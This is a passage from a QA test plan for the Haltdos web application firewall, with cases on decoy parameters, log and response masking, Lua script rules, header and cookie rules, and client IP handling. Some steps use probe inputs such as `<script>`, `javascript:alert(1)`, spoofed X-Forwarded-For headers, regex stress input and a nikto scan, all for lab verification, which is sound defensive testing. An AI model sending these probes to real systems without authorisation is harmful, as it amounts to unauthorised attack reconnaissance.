- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-040: Deception Rule: decoy parameters

**Test Case ID:** WAF-040

**Feature:** Deception Rule: decoy parameters

**Edition:** E (decoys vs advanced bots)

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/deception_rules/

**Objective:** Verify decoy parameters are embedded and tampering with them is penalised.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Rule on a page with links and a POST form; Decoy URI `/login`, Decoy Methods GET/POST.

**Test Procedure:**

1. Fetch the page via the WAF and via the origin; diff the HTML for added parameters/hidden inputs.
2. Follow normal links/forms (pass).
3. Submit a request that includes/modifies the decoy parameter.
4. Check the action (Drop & Record / blacklist) and Incidents.

**Expected Result:**
Decoys appear only in WAF-served pages; interacting with a decoy triggers the configured action; normal browsing is unaffected.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-041: Log Rule: mask password in WAF logs (KB 1011)

**Test Case ID:** WAF-041

**Feature:** Log Rule: mask password in WAF logs (KB 1011)

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/log_rules

**Objective:** Verify sensitive request values are masked in WAF logs. This is LOG masking, not response masking.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Log Rule URI `/login`, POST, parameter `pass`.

**Test Procedure:**

1. POST `user=alice&pass=Secret123!` to /login.
2. Open the incident/access log record for the request.
3. Check whether `Secret123!` appears anywhere (request params, body, raw).
4. Confirm the origin still received the real password.

**Expected Result:**
Password appears masked (asterisks per KB 1011) in WAF logs; origin receives the real value. Traffic is not altered.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-042: Defacement Rule (v8 page)

**Test Case ID:** WAF-042

**Feature:** Defacement Rule (v8 page)

**Edition:** E (anti-defacement)

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/defacementRule/

**Objective:** Verify the Defacement Rule matches suspicious content-altering requests.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Doc page only lists Log-rule-style fields; behaviour beyond that is NOT STATED.

**Test Procedure:**

1. Create a Defacement Rule for `/` with a pattern such as `defaced-by`.
2. Send POST/PUT requests carrying the pattern.
3. Observe the action, Incidents and any checksum/integrity options in the UI.
4. Record every UI option actually offered.

**Expected Result:**
Requests matching the rule are handled per the configured action. Record whether checksum/integrity monitoring (mentioned in docs) is available.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-043: Error Rule: custom page per HTTP error code

**Test Case ID:** WAF-043

**Feature:** Error Rule: custom page per HTTP error code

**Edition:** P+E (custom error pages)

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/error_rules

**Objective:** Verify custom error pages replace backend errors (Case 9002/9003).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Custom page created under the application's Pages section.

**Test Procedure:**

1. Trigger 404 and 500 from the origin.
2. Create Error Rules mapping 404 and 500 to custom pages.
3. Retrigger and compare responses.
4. Stop the origin to produce 502 and verify the custom 502 page.

**Expected Result:**
Custom pages are returned; no server software/version or stack trace leaks.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-044: Rule Conditions: locations, operators, request vs response phase

**Test Case ID:** WAF-044

**Feature:** Rule Conditions: locations, operators, request vs response phase

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/conditions

**Objective:** Verify condition Find Locations, Match Conditions and phase.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. A Firewall Rule that uses Add Condition.

**Test Procedure:**

1. Condition Phase Request: Header Value `User-Agent` Pattern Exists `curl`; confirm curl is affected and a browser UA is not.
2. Cookie Name/Value, SRC IP, Country and Client Browser/OS/Device locations (one each).
3. Phase Response with HTTP Response Code 404 and action Send Custom Response.
4. Test Equals, Not Equals, Min/Max Length, Greater/Less Than.
5. Add two conditions in one rule; confirm AND logic.

**Expected Result:**
Rule applies only when all conditions match. Regex flavour and Variable Expression syntax are NOT STATED: record behaviour.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-045: Regex matching accuracy

**Test Case ID:** WAF-045

**Feature:** Regex matching accuracy

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/firewall_rules

**Objective:** Verify regex anchoring, case handling and special characters.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. URI regex `^/api/v[0-9]+/users$`: test `/api/v1/users`, `/api/v1/users/1`, `/API/v1/users`.
2. Pattern `(?i)admin` vs `admin` against `Admin`.
3. Pattern with encoded input `%61dmin`.
4. Very long input against a nested-quantifier regex (observe latency only).

**Expected Result:**
Matching follows anchors; case behaviour documented in Remarks; no latency spike for crafted input.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-046: Custom variables and Variable Rules

**Test Case ID:** WAF-046

**Feature:** Custom variables and Variable Rules

**Edition:** NS (docs on v6 pages)

**Documentation Reference:** https://docs.haltdos.com/cloud/waf/listener/rules/variablerule/

**Objective:** Verify SET / DELETE / INCREMENT / DECREMENT and variable scopes (Global/Transaction/Session/Custom).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Variable created (Listener > Variables).

**Test Procedure:**

1. Create a Variable Rule that SETs the variable from a request value.
2. Create a Firewall condition 'Variable Expression' using it.
3. Test INCREMENT across 3 requests in the same session.
4. Check scope behaviour for Transaction vs Session.

**Expected Result:**
Values persist per scope and drive conditions. Scope semantics are NOT STATED: record observed behaviour.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-047: Rule staging policy

**Test Case ID:** WAF-047

**Feature:** Rule staging policy

**Edition:** NOT STATED per edition (v7 page)

**Documentation Reference:** https://docs.haltdos.com/v7/enterprise/waf/listener/rulestaging

**Objective:** Verify rules run as STAGED then auto-promote per policy.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Staging Settings available in Listener > Advanced Settings.

**Test Procedure:**

1. Set Staging Policy Manual; create a firewall rule; confirm it is not enforced.
2. Switch to Minimal Request & Duration with low values; generate traffic.
3. Check Signatures/rule status and Incidents for 'Staged Rule Match'.
4. Promote manually and test enforcement.

**Expected Result:**
Staged rules log matches without enforcement until promoted. Docs defaults conflict (10000 vs 1000 requests; 7 vs 4 days): record actual defaults.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-048: Action matrix: blocking family

**Test Case ID:** WAF-048

**Feature:** Action matrix: blocking family

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/

**Objective:** Verify DROP, TMP_BLACKLIST, TARPIT, TERMINATE_CONNECTION, BLOCK_USER_SESSION.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Five Firewall/Rate Limit rules, one per action, on different URIs.

**Test Procedure:**

1. Trigger each action.
2. Measure response time for TARPIT (profile Tarpit Delay 5 s / Duration 300 s per v7 Advance Settings).
3. Verify TERMINATE_CONNECTION closes without HTTP response.
4. Verify BLOCK_USER_SESSION affects only the session.

**Expected Result:**
Each action behaves as named; record the HTTP behaviour (status/reset) for each.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-049: Action matrix: pass/allow family

**Test Case ID:** WAF-049

**Feature:** Action matrix: pass/allow family

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/

**Objective:** Verify RECORD, BYPASSED, NO_ACTION, SKIP_LEARNING.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. RECORD: event only, request passes, other rules still evaluated.
2. BYPASSED: request passes and later rules are skipped (add a lower-priority DROP rule to prove it).
3. NO_ACTION: nothing logged/changed.
4. SKIP_LEARNING: request excluded from ML learning (verify in Discovery).

**Expected Result:**
Actions behave as documented.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-050: Maintenance mode page via Error Rule (Case 9004)

**Test Case ID:** WAF-050

**Feature:** Maintenance mode page via Error Rule (Case 9004)

**Edition:** P+E

**Documentation Reference:** https://docs.haltdos.com/troubleshooting/case-9004

**Objective:** Verify a maintenance page can be served with a 5xx status.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Create a custom maintenance page and an Error Rule.
2. Enable it and request the site.
3. Disable it and request again.

**Expected Result:**
Maintenance page and status are returned while enabled; normal traffic returns afterwards.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

## 9.3 Script Security and Traffic Manipulation (Area C)

#### WAF-051: Script Rule: basic request-phase script

**Test Case ID:** WAF-051

**Feature:** Script Rule: basic request-phase script

**Edition:** NOT STATED per edition (Developer Script Rules)

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/script_rules

**Objective:** Verify a Lua script returning 1 triggers the configured action. Script Rules are custom logic, NOT general XSS signatures.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Script Rule on URI `/scripted`, Evaluation Phase Request, Add Condition set, action Drop & Record. Lua API/functions are NOT STATED in docs: use only basic Lua.

**Test Procedure:**

1. Create script: `if ngx.var.http_x_test == "1" then return 1 end return 0` (adapt syntax to the editor's examples).
2. Send a request without `X-Test` header (should pass).
3. Send with `X-Test: 1`.
4. Check the backend access/echo log: did the request reach the origin?
5. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Request with the header is mitigated and logged; without it passes. Returning anything other than 1 performs no action.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-052: Script Rule: error handling, action None, multiple scripts

**Test Case ID:** WAF-052

**Feature:** Script Rule: error handling, action None, multiple scripts

**Edition:** NOT STATED

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/script_rules

**Objective:** Verify documented edge behaviour: compilation error = no action, No Action ignores the script, only the first matching script runs.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Save a script with a syntax error; send the trigger request; confirm the request is processed normally.
2. Set action to No Action with a valid script; confirm it is ignored.
3. Create two scripts for the same URI with different priorities and actions; confirm only the first matched script acts.
4. If Temporary Blacklist action is chosen with duration 0, confirm the script is ignored.

**Expected Result:**
Behaviour matches docs; any deviation is a finding.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-053: Script Rule: response phase

**Test Case ID:** WAF-053

**Feature:** Script Rule: response phase

**Edition:** NOT STATED

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/script_rules

**Objective:** Verify scripts can act in the response phase.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Evaluation Phase Response.

**Test Procedure:**

1. Write a script that inspects a response header/status (use only documented features).
2. Request a URI that triggers it.
3. Compare the response with a direct origin response.
4. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Script executes after the origin responds and before the client receives it; record the result. If response modification is unavailable, mark Remarks.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-054: Script injection detection in requests (signature-level)

**Test Case ID:** WAF-054

**Feature:** Script injection detection in requests (signature-level)

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Verify script tags/handlers in different content types are detected. Distinct from Script Rules.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Send `<script>` in query, form body, JSON string, multipart field, cookie.
2. Send `javascript:alert(1)` in a URL parameter used as href.
3. Send HTML entity form `&lt;script&gt;` (should likely pass as inert).
4. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Active script content is mitigated in all inspected locations; encoded inert text is allowed (false-positive check).

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-055: Malicious JavaScript in uploads and bodies

**Test Case ID:** WAF-055

**Feature:** Malicious JavaScript in uploads and bodies

**Edition:** NOT VERIFIED

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Document whether JavaScript content is evaluated in uploads/bodies.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Harmless JS file `x.js` containing `alert(1)`.

**Test Procedure:**

1. Upload `x.js` as multipart file.
2. POST the JS text as `text/plain` and as `application/javascript`.
3. Check events; repeat with AV mode INTERNAL.

**Expected Result:**
Haltdos does not document a malicious-JS detector. Record what is blocked (by extension rule, AV or signature) and mark the rest Not Applicable.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-056: Script/response content filtering via Response Rule or Transform

**Test Case ID:** WAF-056

**Feature:** Script/response content filtering via Response Rule or Transform

**Edition:** E (Response Rule); Transform edition NS

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/response_rules

**Objective:** Verify response script content can be stripped or encoded.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Page contains an inline `<script>legacy()</script>` block.

**Test Procedure:**

1. Create a Response Rule (REPLACE) or Transform rule (HTML Encode / Set or Replace) targeting the script text.
2. Fetch via WAF and via origin; diff.
3. Confirm the page still renders.

**Expected Result:**
Targeted content is replaced/encoded only in the WAF response. Native 'script filtering' is NOT STATED; this tests available mechanisms.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-057: Request header add/overwrite/remove (Header Rule)

**Test Case ID:** WAF-057

**Feature:** Request header add/overwrite/remove (Header Rule)

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/cloud/waf/listener/rules/headerrules/

**Objective:** Verify Header Rules modify headers sent to the origin (KB 1003).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Header Rule, Evaluation Phase Request. Origin echoes headers. Doc page is under Cloud docs: confirm UI labels.

**Test Procedure:**

1. Add `X-WAF-Test: 1` to requests.
2. Overwrite `User-Agent` with a search/replace pattern ($n capture groups).
3. Remove `X-Debug` sent by the client.
4. Send a client-supplied `X-WAF-Test: spoofed` and verify the final value.

**Expected Result:**
Origin receives the modified headers; client-supplied spoofed values are overwritten as configured.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-058: Response header add/overwrite/remove

**Test Case ID:** WAF-058

**Feature:** Response header add/overwrite/remove

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/cloud/waf/listener/rules/headerrules/

**Objective:** Verify Header Rules in Response phase add security headers and strip disclosure headers.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Add `X-Content-Type-Options: nosniff` and `Strict-Transport-Security`.
2. Remove `Server`/`X-Powered-By` if the origin sets them.
3. Compare `curl -sI` via WAF and via origin.

**Expected Result:**
Headers appear/disappear as configured in WAF responses only.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-059: Cookie manipulation via Header Rule

**Test Case ID:** WAF-059

**Feature:** Cookie manipulation via Header Rule

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/kb/waf/kb-1004

**Objective:** Verify Add Cookie / Overwrite Cookie / Remove Cookie (response phase).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Add cookie `wafcookie=1; Path=/` in the response phase.
2. Overwrite the origin's `JSESSIONID` attributes.
3. Remove another cookie.
4. Check `Set-Cookie` headers with curl -i.

**Expected Result:**
Set-Cookie headers match configuration.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-060: Cookie security flags and signed (immutable) cookies

**Test Case ID:** WAF-060

**Feature:** Cookie security flags and signed (immutable) cookies

**Edition:** NOT STATED per edition

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/policy/web_policy

**Objective:** Verify HttpOnly, Secure, SameSite and Immutable cookie signing.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Web Policy cookie settings for cookie name `sid`; Immutable validity default 86400 s.

**Test Procedure:**

1. Enable HttpOnly, Secure, SameSite=STRICT for `sid`.
2. Log in; inspect Set-Cookie.
3. Modify the cookie value client-side and replay.
4. Replay after Immutable validity expires (use a short value in lab).

**Expected Result:**
Flags are present; modified signed cookies are rejected; expired cookies handled per setting.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-061: Credit card number masking in responses (KB 1057)

**Test Case ID:** WAF-061

**Feature:** Credit card number masking in responses (KB 1057)

**Edition:** E (Response filtering)

**Documentation Reference:** https://docs.haltdos.com/kb/waf/kb-1057

**Objective:** Verify the WAF hides card numbers in responses (actual response masking).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Origin page that returns test PANs (`4111 1111 1111 1111`) and SSN-like values.

**Test Procedure:**

1. Fetch the page directly from the origin; note raw values.
2. Add a Response Rule with Replace Content and the card/SSN hiding option (KB 1057).
3. Fetch via WAF.
4. Check that formatting variants (spaces, dashes, JSON field) are masked.
5. Check non-card numbers (order numbers) are not altered.

**Expected Result:**
Card numbers appear masked in WAF responses; the origin response is unchanged; non-card numbers unaffected.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-062: SSN / PII masking in responses

**Test Case ID:** WAF-062

**Feature:** SSN / PII masking in responses

**Edition:** E

**Documentation Reference:** https://docs.haltdos.com/kb/waf/kb-1057

**Objective:** Verify SSN and other PII patterns are masked in HTML and JSON responses.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Test SSN `123-45-6789`, e-mail and phone values in origin responses.

**Test Procedure:**

1. Fetch HTML and JSON responses via the origin and the WAF.
2. Compare masking per format.
3. Test gzip-encoded origin responses.
4. Document which PII types are covered (docs name Credit Card and SSN).

**Expected Result:**
SSN is masked; other PII (e-mail, phone) masked only if a pattern is configured. Record coverage gaps.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-063: Masking vs filtering vs encryption: distinction check

**Test Case ID:** WAF-063

**Feature:** Masking vs filtering vs encryption: distinction check

**Edition:** Mixed

**Documentation Reference:** https://docs.haltdos.com/kb/waf/kb-1011

**Objective:** Prove the three mechanisms are different: Log Rule masks WAF LOGS, Response Rule alters RESPONSES, Tamper Rule transforms FORM FIELDS in the browser.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Tests for Log Rule, Response Rule and Tamper Rule configured.

**Test Procedure:**

1. Submit a login form with a known password and card number.
2. Capture: (a) browser response HTML, (b) origin log, (c) WAF incident/access log.
3. Fill the table in Remarks: where is each value masked/encrypted/visible?
4. Confirm that enabling one mechanism does not imply the others.

**Expected Result:**
Log Rule affects logs only; Response Rule affects responses only; Tamper affects field delivery. Document any overlap.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-064: IP transparency vs reverse proxy (KB 1067)

**Test Case ID:** WAF-064

**Feature:** IP transparency vs reverse proxy (KB 1067)

**Edition:** NOT STATED per edition

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/Setting/operational/

**Objective:** Verify origin sees the real client IP in IP Transparency mode.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Network route for return traffic through the WAF as required by IP transparency.

**Test Procedure:**

1. Mode Reverse Proxy: request from a known client IP; origin log shows WAF IP.
2. Switch Operational Mode to IP Transparency; deploy; repeat.
3. Check the origin log for the client IP.
4. Confirm application still functions (return path).

**Expected Result:**
Reverse Proxy: origin sees WAF IP. IP Transparency: origin sees client IP.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-065: Client IP Location (XFF handling)

**Test Case ID:** WAF-065

**Feature:** Client IP Location (XFF handling)

**Edition:** NOT STATED

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/Setting/operational/

**Objective:** Verify Client IP Location (SRC-IP / X-FORWARDED-FOR / X-REAL-IP / X-PROXYUSER-IP) determines the IP used for rules and logs.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. An upstream proxy/CDN or tester can set headers.

**Test Procedure:**

1. With SRC-IP, send `X-Forwarded-For: 203.0.113.9`; check incident source IP.
2. Switch to X-FORWARDED-FOR and repeat.
3. Test spoofed XFF from an untrusted client.
4. Test IP blacklist behaviour with each setting.

**Expected Result:**
Logged/enforced IP follows the setting; record spoofing exposure when XFF is trusted from any source.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-066: Server information disclosure

**Test Case ID:** WAF-066

**Feature:** Server information disclosure

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/troubleshooting/case-9002

**Objective:** Verify server banners, stack traces and versions are hidden.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Compare headers `Server`, `X-Powered-By`, `X-AspNet-Version` direct vs via WAF.
2. Trigger 404/500/400 (`/%`), long URL, invalid method.
3. Check WAF's own error/block pages for product/version disclosure.
4. Run `nikto -h https://<WAF>` for information leakage (lab).

**Expected Result:**
No origin version or stack trace in responses after Header/Error rules; document WAF's own banner/page content.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-067: Transform Rules

**Test Case ID:** WAF-067

**Feature:** Transform Rules

**Edition:** NOT STATED per edition

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/rules/

**Objective:** Verify Transformation options: XML to JSON, JSON to XML, HTML Encode, Set or Replace, Remove Argument.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Listener Rules > Transform, v9.

**Test Procedure:**

1. Create Remove Argument for `debug`; request `?debug=1&a=2`; check origin receives only `a=2`.
2. Create Set or Replace for argument `role`; send `role=admin`.
3. Create HTML Encode on an argument; send `<b>`.
4. Test XML to JSON on a POST to a JSON-only origin endpoint.

**Expected Result:**
Origin receives the transformed data; client response unchanged unless configured.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-068: Redirection / URL rewrite rules

**Test Case ID:** WAF-068

**Feature:** Redirection / URL rewrite rules

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/kb/waf/kb-1001

**Objective:** Verify Redirectional rules (Match URL, Forward URL, 301/302/307/308) and condition-based redirect (KB 1044).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.
